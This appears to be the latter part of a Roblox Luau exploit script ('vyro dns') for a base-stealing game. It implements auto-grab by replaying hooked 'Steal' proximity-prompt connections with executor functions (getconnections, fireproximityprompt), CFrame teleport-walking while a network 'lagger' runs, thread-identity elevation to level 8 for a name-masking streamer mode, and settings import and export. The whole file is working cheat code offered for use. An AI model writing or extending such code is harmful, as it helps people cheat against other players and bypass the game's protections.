if LocalPlayer then LocalPlayer:GetAttributeChangedSignal("Stealing"):Connect(applyCarry) end
autoToggle = switchRow(autoRowBox, 0, "Switch automatically", Engine.autoCarry, setAuto)

carryBox.FocusLost:Connect(function()
	local v, ok = parseDelay(carryBox.Text, Engine.carryDelay)
	Engine.carryDelay = v carryBox.Text = string.format("%g", Engine.carryDelay) if Engine.carry then applyActive() end
	if ok then saveSettings() else toast("warn", "!", "Carry delay unchanged", { key = "parse" }) end
end)
carryPowerBox.FocusLost:Connect(function()
	local v, ok = parsePowerM(carryPowerBox.Text, Engine.carryPower)
	Engine.carryPower = v carryPowerBox.Text = string.format("%g", Engine.carryPower / 1000000) if Engine.carry then applyActive() end
	if ok then saveSettings() else toast("warn", "!", "Carry size unchanged", { key = "parse" }) end
end)

----------------------------------------------------------------------
-- 25 · Auto grab — Yandre Duels (FIBER) v2, ported verbatim. Forced 15 / 1.3.
--
-- Target finder walks workspace.Plots → each plot's AnimalPodiums → Base.Spawn,
-- skipping your own base (PlotSign.YourBase enabled), and returns the nearest
-- "Steal" ProximityPrompt within RADIUS. The orchestrator captures the prompt's
-- own PromptButtonHoldBegan / Triggered connections and replays them, holds for
-- HOLD_MIN, then fires once inside FIRE_RANGE. Progress drives GJ, which the bar
-- reads. If this game has no Plots tree the finder returns nil and the loop idles.
----------------------------------------------------------------------

local GRAB = {
	busy = false, active = false, progress = 0, generation = 0, startTime = 0,
	phase = "idle", totalSteals = 0, failedSteals = 0, lastResult = "",
	data = setmetatable({}, { __mode = "k" }),
}
local GCFG = { RADIUS = 15, HOLD_MIN = 1.3, HOLD_MAX = 2.6, NEAR_TARGET_RANGE = 20, ENTRY_DELAY = 0.3, FIRE_RANGE = 12, COOLDOWN = 0.45, TRIGGER_RADIUS = 10, SAFE = 0.5 }
local GJ = 0                                   -- hold progress 0..1, read by the bar
local gTargetCache = { prompt = nil, radius = 0, expiresAt = 0 }
local gPromptByHost = setmetatable({}, { __mode = "k" })

local function grabRoot()
	local ch = LocalPlayer and LocalPlayer.Character
	local r = ch and (ch:FindFirstChild("HumanoidRootPart") or ch:FindFirstChild("UpperTorso") or ch:FindFirstChild("Torso"))
	return r
end
-- Bi: the "Steal" prompt under a host part/model, cached per host.
local function findStealPrompt(host)
	if not host then return nil end
	local cached = gPromptByHost[host]
	if cached and cached.Parent and cached:IsA("ProximityPrompt") and cached.ActionText and cached.ActionText:find("Steal") then
		return cached
	end
	local attach = host:FindFirstChild("PromptAttachment")
	local list = (attach and attach:GetChildren()) or host:GetDescendants()
	for _, d in ipairs(list) do
		if d:IsA("ProximityPrompt") and d.ActionText and d.ActionText:find("Steal") then
			gPromptByHost[host] = d
			return d
		end
	end
	gPromptByHost[host] = nil
	return nil
end
-- gi: nearest Steal prompt within radius, over Plots → AnimalPodiums → Base.Spawn.
local function findTarget(radius)
	radius = math.max(0, tonumber(radius) or GCFG.RADIUS)
	if gTargetCache.expiresAt > tick() and gTargetCache.radius == radius and gTargetCache.prompt and gTargetCache.prompt.Parent then
		return gTargetCache.prompt
	end
	local root = grabRoot()
	local plots = Workspace:FindFirstChild("Plots")
	local best, bestD2, target = math.huge, radius * radius, nil
	if root and plots then
		for _, plot in ipairs(plots:GetChildren()) do
			local sign = plot:FindFirstChild("PlotSign")
			local yourBase = sign and sign:FindFirstChild("YourBase")
			if plot:IsA("Model") and not (yourBase and yourBase:IsA("BillboardGui") and yourBase.Enabled) then
				local podiums = plot:FindFirstChild("AnimalPodiums")
				if podiums then
					for _, podium in ipairs(podiums:GetChildren()) do
						local base = podium:FindFirstChild("Base")
						local spawn = base and base:FindFirstChild("Spawn")
						if spawn and spawn:IsA("BasePart") then
							local off = spawn.Position - root.Position
							local d2 = off:Dot(off)
							if d2 <= bestD2 and d2 < best then
								local p = findStealPrompt(spawn)
								if p then best, target = d2, p end
							end
						end
					end
				end
			end
		end
	end
	gTargetCache.prompt, gTargetCache.radius, gTargetCache.expiresAt = target, radius, tick() + 0.12
	return target
end
_G.__YandreAutoGrabTargetInRadius = function(r) return findTarget(tonumber(r) or GCFG.RADIUS) ~= nil end
-- Li: distance from the player to a prompt.
local function promptDistance(p)
	local root = grabRoot()
	if not root then return math.huge end
	local par = p.Parent
	local bp = par
	if bp and bp:IsA("Attachment") then bp = bp.Parent end
	if bp and bp:IsA("BasePart") then return (bp.Position - root.Position).Magnitude end
	local ok, wp = pcall(function() return par and par.WorldPosition end)
	if ok and typeof(wp) == "Vector3" then return (wp - root.Position).Magnitude end
	return math.huge
end
-- capture the prompt's own connections, once per prompt.
local function captureConns(p)
	local d = GRAB.data[p]
	if d then return d end
	d = { hold = {}, trigger = {}, ready = true }
	if typeof(getconnections) == "function" then
		pcall(function() for _, c in ipairs(getconnections(p.PromptButtonHoldBegan)) do if c.Function then table.insert(d.hold, c.Function) end end end)
		pcall(function() for _, c in ipairs(getconnections(p.Triggered)) do if c.Function then table.insert(d.trigger, c.Function) end end end)
	end
	GRAB.data[p] = d
	return d
end
-- ji: replay the trigger connections, else fireproximityprompt, else InputHold.
local function fireGrab(p, d)
	if not p or not p.Parent or stealingNow() then return false end
	local ok = false
	for _, fn in ipairs(d.trigger) do if pcall(fn) then ok = true end end
	if not ok and not stealingNow() and typeof(fireproximityprompt) == "function" then ok = pcall(fireproximityprompt, p) or ok end
	if not ok and not stealingNow() then ok = pcall(function() p:InputHoldBegin() task.wait(0.05) p:InputHoldEnd() end) end
	return ok
end
-- yi: hold HOLD_MIN, then fire once inside FIRE_RANGE, with HOLD_MAX timeout.
local function orchestrate(p)
	if GRAB.busy or not p or not p.Parent or stealingNow() then return end
	local d = captureConns(p)
	if #d.trigger == 0 then GRAB.data[p] = nil d = captureConns(p) end
	if not d.ready then return end
	d.ready = false
	GRAB.busy, GRAB.active, GRAB.startTime, GRAB.progress, GRAB.phase = true, true, tick(), 0, "holding"
	GRAB.generation += 1
	local gen = GRAB.generation
	task.spawn(function()
		for _, fn in ipairs(d.hold) do task.spawn(function() pcall(fn) end) end
		local start = tick()
		while GRAB.busy and tick() - start < GCFG.HOLD_MIN do
			if gen ~= GRAB.generation then return end
			GRAB.progress = math.clamp((tick() - start) / GCFG.HOLD_MIN, 0, 1) GJ = GRAB.progress
			task.wait(0.05)
		end
		if gen ~= GRAB.generation then return end
		GRAB.progress, GJ, GRAB.phase = 1, 1, "waiting"
		local nearAtStart, fired = promptDistance(p) <= GCFG.FIRE_RANGE, false
		while gen == GRAB.generation and p.Parent and Engine.autoGrab and not stealingNow() do
			GRAB.progress, GJ = 1, 1
			local dist = promptDistance(p)
			if dist > GCFG.NEAR_TARGET_RANGE and tick() - start > GCFG.HOLD_MAX then break end
			if dist <= GCFG.FIRE_RANGE then
				if not nearAtStart then
					task.wait(GCFG.ENTRY_DELAY)
					if gen ~= GRAB.generation or not p.Parent or promptDistance(p) > GCFG.FIRE_RANGE then task.wait(0.05) continue end
				end
				GRAB.phase = "triggering"
				if not fireGrab(p, d) then GRAB.phase = "waiting" task.wait(0.05) continue end
				GRAB.totalSteals += 1 GRAB.lastResult = "Stole" GRAB.phase = "success" fired = true break
			end
			task.wait(0.05)
		end
		if gen ~= GRAB.generation then return end
		GRAB.active, GRAB.busy, d.ready = false, false, true
		if not fired then GRAB.failedSteals += 1 GRAB.lastResult = "Missed window" GRAB.phase = "failed" end
		task.wait(GCFG.COOLDOWN)
		if gen ~= GRAB.generation then return end
		GRAB.progress, GJ, GRAB.phase = 0, 0, "idle"
	end)
end
-- Heartbeat driver: throttled, gated, pick target in radius, orchestrate.
do
	local acc = 0
	RunService.Heartbeat:Connect(function(dt)
		if not Engine.autoGrab then return end
		acc += dt
		if acc < 0.15 then return end
		acc = 0
		if stealingNow() or GRAB.busy then return end
		local t = findTarget(GCFG.RADIUS)
		if t then orchestrate(t) end
	end)
end

----------------------------------------------------------------------
-- their steal bar (FIBER), palette = ours; reads GJ
----------------------------------------------------------------------

local grabGui = make("ScreenGui", { Name = randName(), ResetOnSpawn = false, ZIndexBehavior = Enum.ZIndexBehavior.Sibling, IgnoreGuiInset = true, DisplayOrder = 9998, Enabled = false, Parent = hostGui() })
ENV.__vyro_grab_bar = grabGui
local BAR_W, BAR_H = 232, 56
local grabBar = make("Frame", { AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0.8, 0), Size = UDim2.fromOffset(BAR_W, BAR_H), BackgroundColor3 = L.white, ZIndex = 2, Parent = grabGui })
corner(grabBar, 16)
grad(grabBar, Color3.fromRGB(32, 32, 35), Color3.fromRGB(24, 24, 26), 90)
local grabBarSt = stroke(grabBar, Color3.fromRGB(64, 64, 70), 0.2, 1.5)
local grabScale = scaleOf(grabBar)
local grabPip = make("Frame", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 20, 0.5, 0), Size = UDim2.fromOffset(7, 7), BackgroundColor3 = L.off, ZIndex = 6, Parent = grabBar })
corner(grabPip, R_FULL)
make("TextLabel", { Position = UDim2.new(0, 33, 0, 7), Size = UDim2.new(0, 90, 0, 20), BackgroundTransparency = 1, Text = "STEAL", TextColor3 = Color3.fromRGB(237, 237, 237), TextSize = 15, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = grabBar, _font = FONT.heavy })
local grabStats = make("TextLabel", { Position = UDim2.new(0, 33, 0, 28), Size = UDim2.new(1, -120, 0, 14), BackgroundTransparency = 1, Text = "FPS 0 · PING 0ms", TextColor3 = Color3.fromRGB(150, 150, 156), TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = grabBar, _font = FONT.med })
local grabTrack = make("Frame", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0), Size = UDim2.fromOffset(70, BAR_H - 20), BackgroundColor3 = Color3.fromRGB(14, 14, 16), ZIndex = 5, Parent = grabBar })
corner(grabTrack, 11)
stroke(grabTrack, Color3.fromRGB(50, 50, 55), 0.4, 1)
local grabFill = make("Frame", { Size = UDim2.fromScale(0, 1), BackgroundColor3 = L.accentDeep, ZIndex = 5, Parent = grabTrack })
corner(grabFill, 11)
grad(grabFill, L.accent:Lerp(L.white, 0.25), L.accent, 90)
local grabPct = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "0%", TextColor3 = Color3.fromRGB(237, 237, 237), TextSize = 15, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 7, Parent = grabTrack, _font = FONT.heavy })

do
	local dragging, dragStart, startPos = false, nil, nil
	grabBar.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then dragging, dragStart, startPos = true, i.Position, grabBar.Position end end)
	UserInputService.InputChanged:Connect(function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - dragStart
			grabBar.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UserInputService.InputEnded:Connect(function(i)
		if (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) and dragging then
			dragging = false grabOffset = Vector2.new(grabBar.Position.X.Offset, grabBar.Position.Y.Offset) saveSettings()
		end
	end)
end

-- bar render: fill tracks GJ (their smoothing), pip + percent + FPS/PING.
do
	local disp, statFrames, statElapsed = 0, 0, 0
	RunService.Heartbeat:Connect(function(dt)
		local vis = Engine.autoGrab or GJ > 0.001
		if vis ~= grabGui.Enabled then grabGui.Enabled = vis end
		if not vis then disp = 0 return end
		local target = math.clamp(GJ, 0, 1)
		local rate = GJ > disp and 9 or 12
		disp += (target - disp) * (1 - math.exp(-rate * dt))
		if math.abs(disp - target) < 0.005 then disp = target end
		grabFill.Size = UDim2.fromScale(math.clamp(disp, 0, 1), 1)
		local pct = math.clamp(math.floor(GJ * 100 + 0.5), 0, 100)
		grabPct.Text = pct .. "%"
		local active = GJ > 0 or GRAB.phase == "holding" or GRAB.phase == "waiting" or GRAB.phase == "triggering"
		grabPip.BackgroundColor3 = active and L.accent or L.off
		statFrames += 1 statElapsed += dt
		if statElapsed >= 0.5 then
			local ping = 0
			pcall(function() ping = math.floor(LocalPlayer:GetNetworkPing() * 1000 + 0.5) end)
			grabStats.Text = string.format("FPS %d · PING %dms", math.floor(statFrames / statElapsed + 0.5), ping)
			statFrames, statElapsed = 0, 0
		end
	end)
end

local function setAutoGrab(on)
	Engine.autoGrab = on
	if on then
		GJ = 0 GRAB.phase = "idle"
		grabGui.Enabled = true grabScale.Scale = 0.85 spring(grabScale, "bouncy", { Scale = 1 })
		strokeTo(grabBarSt, L.accent, 0.1, "snappy") toast("ok", "✓", "Auto grab on · 15 studs", { key = "grab" })
	else
		GRAB.generation += 1 GRAB.busy = false GJ = 0
		strokeTo(grabBarSt, Color3.fromRGB(64, 64, 70), 0.2, "snappy")
		grabPip.BackgroundColor3 = L.off toast("info", "~", "Auto grab off", { key = "grab" })
	end
	saveSettings()
end
grabToggle = switchRow(autoMationBox, 0, "Auto grab", Engine.autoGrab, setAutoGrab)

----------------------------------------------------------------------
-- 26 · CFrame walk — 7 studs / 0.1s along MOVE direction,
--      only while you are moving AND the lagger (DNS) is active.
----------------------------------------------------------------------

task.spawn(function()
	while screenGui and screenGui.Parent do
		if not Engine.cframeWalk then task.wait(0.1) continue end
		if not Engine.running then task.wait(0.1) continue end   -- only active while DNS is on
		local hum, root = charParts()
		if hum and root then
			local md = hum.MoveDirection
			if md.Magnitude > 0.1 then                           -- only moves if you move
				pcall(function() root.CFrame = root.CFrame + md.Unit * (Engine.carry and WALK_CARRY_STUDS or WALK_STUDS) end)
			end
		end
		task.wait(WALK_DELAY)
	end
end)
local function setCframeWalk(on)
	Engine.cframeWalk = on
	if on then toast("ok", "✓", Engine.running and "CFrame walk on" or "CFrame walk on · needs DNS", { key = "walk" })
	else toast("info", "~", "CFrame walk off", { key = "walk" }) end
	saveSettings()
end
walkToggle = switchRow(autoMationBox, 34, "CFrame walk", Engine.cframeWalk, setCframeWalk)

----------------------------------------------------------------------
-- 27 · STREAMER MODE (OG name mask, FPS-fixed cadences)
----------------------------------------------------------------------

local streamerOn = false
local streamGradients = {}
local MASK_TEXT = "vyro dns buyer"

local frostTargets = { verContainer, autoContainer }
local frostPanels = {}
for i = 1, #frostTargets do
	local p = make("Frame", { Name = "Frost", BackgroundColor3 = L.ctrlHi, BackgroundTransparency = 0, Active = true, Visible = false, ZIndex = 40, Parent = card })
	corner(p, R_FIELD)
	grad(p, L.ctrlHi, L.ctrl, 115)
	frostPanels[i] = p
end

local maskedEntries = {}
local function elevateIdentity()
	if type(setthreadidentity) == "function" then pcall(setthreadidentity, 8) end
	if type(setidentity) == "function" then pcall(setidentity, 8) end
	if type(syn) == "table" and type(syn.set_thread_identity) == "function" then pcall(syn.set_thread_identity, 8) end
end
local function maskName(s, uname, disp)
	local out, i, n = {}, 1, #s
	local mlen = #MASK_TEXT
	while i <= n do
		if string.sub(s, i, i + mlen - 1) == MASK_TEXT then out[#out + 1] = MASK_TEXT i = i + mlen
		elseif uname ~= "" and string.sub(s, i, i + #uname - 1) == uname then out[#out + 1] = MASK_TEXT i = i + #uname
		elseif disp ~= "" and string.sub(s, i, i + #disp - 1) == disp then out[#out + 1] = MASK_TEXT i = i + #disp
		else out[#out + 1] = string.sub(s, i, i) i = i + 1 end
	end
	return table.concat(out)
end
-- scanCore=false skips CoreGui (its big tree); names there change rarely, so we
-- walk it only occasionally. PlayerGui + characters carry most live name labels.
local function maskRoots(scanCore)
	local roots = {}
	local okPg, pg = pcall(function() return LocalPlayer and LocalPlayer:FindFirstChildOfClass("PlayerGui") end)
	if okPg and pg then roots[#roots + 1] = pg end
	if scanCore then roots[#roots + 1] = CoreGuiService end
	local okPl, players = pcall(function() return Players:GetPlayers() end)
	if okPl and players then
		for _, plr in ipairs(players) do local char = plr.Character if char then roots[#roots + 1] = char end end
	end
	return roots
end
local function maskScan(scanCore)
	if not LocalPlayer then return end
	local uname = LocalPlayer.Name or ""
	if uname == "" then return end
	local okD, disp = pcall(function() return LocalPlayer.DisplayName end)
	disp = (okD and type(disp) == "string") and disp or ""
	for obj, entry in pairs(maskedEntries) do
		if not obj.Parent then
			if entry.grad then pcall(function() entry.grad:Destroy() end) end
			if entry.original ~= nil then pcall(function() obj.Text = entry.original end) end
			maskedEntries[obj] = nil
		end
	end
	for _, root in ipairs(maskRoots(scanCore)) do
		local okDesc, descs = pcall(function() return root:GetDescendants() end)
		if okDesc and descs then
			for _, obj in ipairs(descs) do
				local cls = obj.ClassName
				if cls == "TextLabel" or cls == "TextButton" or cls == "TextBox" then
					local okTxt, txt = pcall(function() return obj.Text end)
					if okTxt and type(txt) == "string" and txt ~= "" then
						local hit = string.find(txt, uname, 1, true) ~= nil or (disp ~= "" and string.find(txt, disp, 1, true) ~= nil)
						if hit then
							local entry = maskedEntries[obj]
							if not entry then entry = { original = txt } maskedEntries[obj] = entry end
							if txt ~= entry.applied then
								local new = maskName(txt, uname, disp)
								if new ~= txt then pcall(function() obj.Text = new end) end
								entry.applied = new
							end
							if not entry.grad then
								local g = Instance.new("UIGradient")
								g.Color = ColorSequence.new({ ColorSequenceKeypoint.new(0.00, L.black), ColorSequenceKeypoint.new(0.50, L.good), ColorSequenceKeypoint.new(1.00, L.black) })
								local okP = pcall(function() g.Parent = obj end)
								if okP and g.Parent then entry.grad = g streamGradients[#streamGradients + 1] = g else g:Destroy() end
							end
						end
					end
				end
			end
		end
	end
end
local function maskClear()
	for obj, entry in pairs(maskedEntries) do
		pcall(function()
			if entry.grad then entry.grad:Destroy() end
			if obj and obj.Parent and entry.original ~= nil then obj.Text = entry.original end
		end)
	end
	table.clear(maskedEntries) table.clear(streamGradients)
end
local function setStreamer(on)
	streamerOn = on Engine.streamer = on
	streamLabel.TextColor3 = on and L.accent or L.textDim
	strokeTo(streamBtnSt, on and L.info or L.hair, on and 0 or 0.4, "snappy")
	if on then elevateIdentity() pcall(maskScan, true)
	else for i = 1, #frostPanels do frostPanels[i].Visible = false end maskClear() end
	saveSettings()
end
streamBtn.MouseButton1Click:Connect(function() setStreamer(not streamerOn) end)

-- one elevated worker. The per-frame GetDescendants walk was the FPS sink; now
-- the full rescan runs at 1s (PlayerGui + characters) with CoreGui only every
-- ~3s, frost repositions at 10Hz, and the gradient sweep at ~30Hz only when
-- there is something to animate. Nothing runs while streamer mode is off.
task.spawn(function()
	elevateIdentity()
	local rescanAcc, coreAcc, frostAcc, gradAcc = 0, 0, 0, 0
	while true do
		local dt = RunService.Heartbeat:Wait()
		if not screenGui or not screenGui.Parent then break end
		if streamerOn then
			frostAcc += dt
			if frostAcc >= 0.1 then
				frostAcc = 0
				for i = 1, #frostTargets do
					local t, p = frostTargets[i], frostPanels[i]
					if (not minimized) and t and t.Parent then
						local s = uiScale.Scale if s <= 0 then s = 1 end
						local rel = (t.AbsolutePosition - card.AbsolutePosition) / s
						p.Position = UDim2.fromOffset(math.floor(rel.X) - 4, math.floor(rel.Y) - 4)
						p.Size = UDim2.fromOffset(math.floor(t.AbsoluteSize.X / s) + 8, math.floor(t.AbsoluteSize.Y / s) + 8)
						p.Visible = true
					else
						p.Visible = false
					end
				end
			end
			if #streamGradients > 0 then
				gradAcc += dt
				if gradAcc >= 0.03 then
					gradAcc = 0
					local off = os.clock() % 2 - 1
					for i = #streamGradients, 1, -1 do
						local g = streamGradients[i]
						if g and g.Parent then pcall(function() g.Offset = Vector2.new(off, 0) end) else table.remove(streamGradients, i) end
					end
				end
			end
			rescanAcc += dt coreAcc += dt
			if rescanAcc >= 1.0 then
				rescanAcc = 0
				local doCore = coreAcc >= 3.0
				if doCore then coreAcc = 0 end
				elevateIdentity()
				pcall(maskScan, doCore)
			end
		end
	end
end)

----------------------------------------------------------------------
-- 28 · SET CODE (export / import)
----------------------------------------------------------------------

local B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local function b64encode(data)
	return ((data:gsub(".", function(x)
		local r, b = "", x:byte()
		for i = 8, 1, -1 do r = r .. (b % 2 ^ i - b % 2 ^ (i - 1) > 0 and "1" or "0") end
		return r
	end) .. "0000"):gsub("%d%d%d?%d?%d?%d?", function(x)
		if #x < 6 then return "" end
		local c = 0
		for i = 1, 6 do c = c + (x:sub(i, i) == "1" and 2 ^ (6 - i) or 0) end
		return B64:sub(c + 1, c + 1)
	end) .. ({ "", "==", "=" })[#data % 3 + 1])
end
local function b64decode(data)
	data = data:gsub("[^" .. B64 .. "=]", "")
	return (data:gsub(".", function(x)
		if x == "=" then return "" end
		local r, f = "", (B64:find(x) - 1)
		for i = 6, 1, -1 do r = r .. (f % 2 ^ i - f % 2 ^ (i - 1) > 0 and "1" or "0") end
		return r
	end):gsub("%d%d%d?%d?%d?%d?%d?%d?", function(x)
		if #x ~= 8 then return "" end
		local c = 0
		for i = 1, 8 do c = c + (x:sub(i, i) == "1" and 2 ^ (8 - i) or 0) end
		return string.char(c)
	end))
end
local function exportCode()
	local payload = { d = Engine.custom, p = Engine.customPower, cd = Engine.carryDelay, cp = Engine.carryPower, a = Engine.autoCarry and 1 or 0, s = guiScale, k = keybinds.activate.Name, g = Engine.autoGrab and 1 or 0, w = Engine.cframeWalk and 1 or 0 }
	local ok, json = pcall(function() return HttpService:JSONEncode(payload) end)
	if not ok or type(json) ~= "string" then return nil end
	return "VYRODNS:" .. b64encode(json) .. ":ENDVYRODNS"
end
local function refreshBoxes()
	powerBox.Text      = string.format("%g", Engine.customPower / 1000000)
	customBox.Text     = string.format("%g", Engine.custom)
	carryBox.Text      = string.format("%g", Engine.carryDelay)
	carryPowerBox.Text = string.format("%g", Engine.carryPower / 1000000)
end
local function importCode(code)
	if type(code) ~= "string" then return false end
	local inner = code:match("^%s*VYRODNS:(.-):ENDVYRODNS%s*$")
	if not inner then return false end
	local ok, json = pcall(b64decode, inner)
	if not ok or type(json) ~= "string" then return false end
	local ok2, data = pcall(function() return HttpService:JSONDecode(json) end)
	if not ok2 or type(data) ~= "table" then return false end
	if type(data.d)  == "number" then Engine.custom      = math.clamp(data.d, DELAY_MIN, DELAY_MAX) end
	if type(data.p)  == "number" then Engine.customPower = math.clamp(math.floor(data.p), POWER_MIN, POWER_MAX) end
	if type(data.cd) == "number" then Engine.carryDelay  = math.clamp(data.cd, DELAY_MIN, DELAY_MAX) end
	if type(data.cp) == "number" then Engine.carryPower  = math.clamp(math.floor(data.cp), POWER_MIN, POWER_MAX) end
	if type(data.a)  == "number" then Engine.autoCarry   = data.a ~= 0 end
	if type(data.k)  == "string" then keybinds.activate  = keyFromName(data.k, keybinds.activate) end
	if type(data.g)  == "number" then Engine.autoGrab    = data.g ~= 0 end
	if type(data.w)  == "number" then Engine.cframeWalk  = data.w ~= 0 end
	refreshBoxes()
	if type(data.s) == "number" then setScale(data.s) end
	applyActive() refreshKey() paintAuto() applyCarry()
	if grabToggle then grabToggle.set(Engine.autoGrab, true) end
	if walkToggle then walkToggle.set(Engine.cframeWalk, true) end
	if Engine.autoGrab ~= grabGui.Enabled then setAutoGrab(Engine.autoGrab) end
	saveSettings()
	return true
end
exportBtn.MouseButton1Click:Connect(function()
	local code = exportCode()
	if not code then toast("alarm", "×", "Export failed", { key = "code" }) return end
	codeBox.Text = code
	local copied = false
	pcall(function() if setclipboard then setclipboard(code) copied = true end end)
	if not copied then pcall(function() if toclipboard then toclipboard(code) copied = true end end) end
	if copied then toast("ok", "✓", "Copied!", { key = "code" }) else toast("warn", "!", "Exported · copy it from the box", { key = "code" }) end
end)
importBtn.MouseButton1Click:Connect(function()
	if importCode(codeBox.Text) then toast("ok", "↓", "Applied!", { key = "code" }) else toast("alarm", "×", "Bad code", { key = "code" }) end
end)

----------------------------------------------------------------------
-- 29 · boot
----------------------------------------------------------------------

local saved = loadSettings()
local startScale = nil
if saved then
	if type(saved.custom) == "number" and saved.custom > 0 then Engine.custom = math.clamp(saved.custom, DELAY_MIN, DELAY_MAX) end
	if type(saved.customPower) == "number" and saved.customPower > 0 then Engine.customPower = math.clamp(math.floor(saved.customPower), POWER_MIN, POWER_MAX) end
	if type(saved.carryDelay) == "number" and saved.carryDelay > 0 then Engine.carryDelay = math.clamp(saved.carryDelay, DELAY_MIN, DELAY_MAX) end
	if type(saved.carryPower) == "number" and saved.carryPower > 0 then Engine.carryPower = math.clamp(math.floor(saved.carryPower), POWER_MIN, POWER_MAX) end
	if type(saved.auto) == "boolean" then Engine.autoCarry = saved.auto end
	if type(saved.scale) == "number" then startScale = saved.scale end
	if type(saved.activate) == "string" then keybinds.activate = keyFromName(saved.activate, keybinds.activate) end
	if type(saved.streamer) == "boolean" then Engine.streamer = saved.streamer end
	if type(saved.autoGrab) == "boolean" then Engine.autoGrab = saved.autoGrab end
	if type(saved.cframeWalk) == "boolean" then Engine.cframeWalk = saved.cframeWalk end
	if type(saved.cardX) == "number" and type(saved.cardY) == "number" then cardOffset = Vector2.new(saved.cardX, saved.cardY) end
	if type(saved.grabX) == "number" and type(saved.grabY) == "number" then grabOffset = Vector2.new(saved.grabX, saved.grabY) end
end

refreshBoxes()
if startScale == nil then
	startScale = (UserInputService.TouchEnabled and not UserInputService.MouseEnabled) and 1.0 or 0.85
end
card.Position = UDim2.new(0.5, cardOffset.X, 0.5, cardOffset.Y)
if grabOffset then grabBar.Position = UDim2.new(0.5, grabOffset.X, 0.8, grabOffset.Y) end

setScale(startScale)
applyActive() refreshKey() paintAuto() applyCarry()
if grabToggle then grabToggle.set(Engine.autoGrab, false) end
if walkToggle then walkToggle.set(Engine.cframeWalk, false) end
grabGui.Enabled = Engine.autoGrab
paintToggles()
syncHeight(false)
if Engine.streamer then setStreamer(true) end

task.defer(function()
	RunService.Heartbeat:Wait()
	syncHeight(false)
	suppressSaveToast = false
end)
